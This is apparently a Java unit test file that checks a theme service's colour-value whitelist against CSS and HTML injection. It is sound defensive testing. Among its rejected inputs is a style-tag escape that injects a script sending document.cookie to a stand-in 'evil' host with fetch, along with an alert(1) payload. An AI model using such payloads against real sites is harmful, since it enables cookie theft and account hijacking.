package com.wowinfo.service.admin;

import com.wowinfo.web.dto.admin.theme.ThemeWriteRequest;
import com.wowinfo.web.error.ApiException;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static org.assertj.core.api.Assertions.assertThatCode;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * ThemeAdminService 검증 단위테스트 (H1) — accent·catColors 가 공개 {@code <style>} 로 주입되므로
 * 색상 형식 화이트리스트를 강제하는지 검증한다. 의존성 없이 {@code validate()} 만 직접 호출한다
 * (검증은 부수효과 없는 순수 로직).
 */
class ThemeAdminServiceValidationTest {

    private final ThemeAdminService service =
            new ThemeAdminService(null, null, null, null, null, null, null);

    private ThemeWriteRequest req(String accent, Map<String, String> catColors) {
        // enum 필드는 null(부분 변경 허용) — 색상 검증만 고립해서 본다.
        return new ThemeWriteRequest(null, accent, null, null, null, null, catColors);
    }

    @Test
    void legitOklchAccent_passes() {
        assertThatCode(() -> service.validate(req("oklch(0.70 0.15 60)", null)))
                .doesNotThrowAnyException();
    }

    @Test
    void legitHexAccent_passes() {
        // 네이티브 <input type=color> 는 #rrggbb 를 내보낸다.
        assertThatCode(() -> service.validate(req("#a1b2c3", null)))
                .doesNotThrowAnyException();
    }

    @Test
    void nullAndBlankAccent_pass() {
        assertThatCode(() -> service.validate(req(null, null))).doesNotThrowAnyException();
        assertThatCode(() -> service.validate(req("  ", null))).doesNotThrowAnyException();
    }

    @Test
    void cssContextEscapeAccent_rejected() {
        // <style> 탈출 + script 주입 페이로드 → 422.
        assertThatThrownBy(() -> service.validate(
                req("red}</style><script>fetch('//evil/'+document.cookie)</script><style>", null)))
                .isInstanceOf(ApiException.class);
    }

    @Test
    void semicolonOrBraceAccent_rejected() {
        assertThatThrownBy(() -> service.validate(req("red;color:blue", null)))
                .isInstanceOf(ApiException.class);
        assertThatThrownBy(() -> service.validate(req("oklch(0.7 0.1 60)}x", null)))
                .isInstanceOf(ApiException.class);
    }

    @Test
    void legitCatColors_pass() {
        assertThatCode(() -> service.validate(req(
                null, Map.of("car", "oklch(0.62 0.15 250)", "it", "#112233"))))
                .doesNotThrowAnyException();
    }

    @Test
    void maliciousCatColor_rejected() {
        assertThatThrownBy(() -> service.validate(
                req(null, Map.of("car", "red}</style><script>alert(1)</script>"))))
                .isInstanceOf(ApiException.class);
    }

    @Test
    void blankPreset_passes() {
        // 커스텀 색 변경 시 프론트(theme/page.tsx)가 "프리셋 해제"를 preset:"" 로 전송 → 미지정으로 허용.
        assertThatCode(() -> service.validate(
                new ThemeWriteRequest("", "oklch(0.7 0.1 60)", "warm", 14, "pretendard", "light", null)))
                .doesNotThrowAnyException();
    }

    @Test
    void knownPreset_passes() {
        assertThatCode(() -> service.validate(
                new ThemeWriteRequest("classic-amber", null, null, null, null, null, null)))
                .doesNotThrowAnyException();
    }

    @Test
    void unknownPreset_rejected() {
        // 빈값만 허용 — 임의 문자열 preset 은 여전히 422(화이트리스트 가드 유지).
        assertThatThrownBy(() -> service.validate(
                new ThemeWriteRequest("bogus-preset", null, null, null, null, null, null)))
                .isInstanceOf(ApiException.class);
    }
}
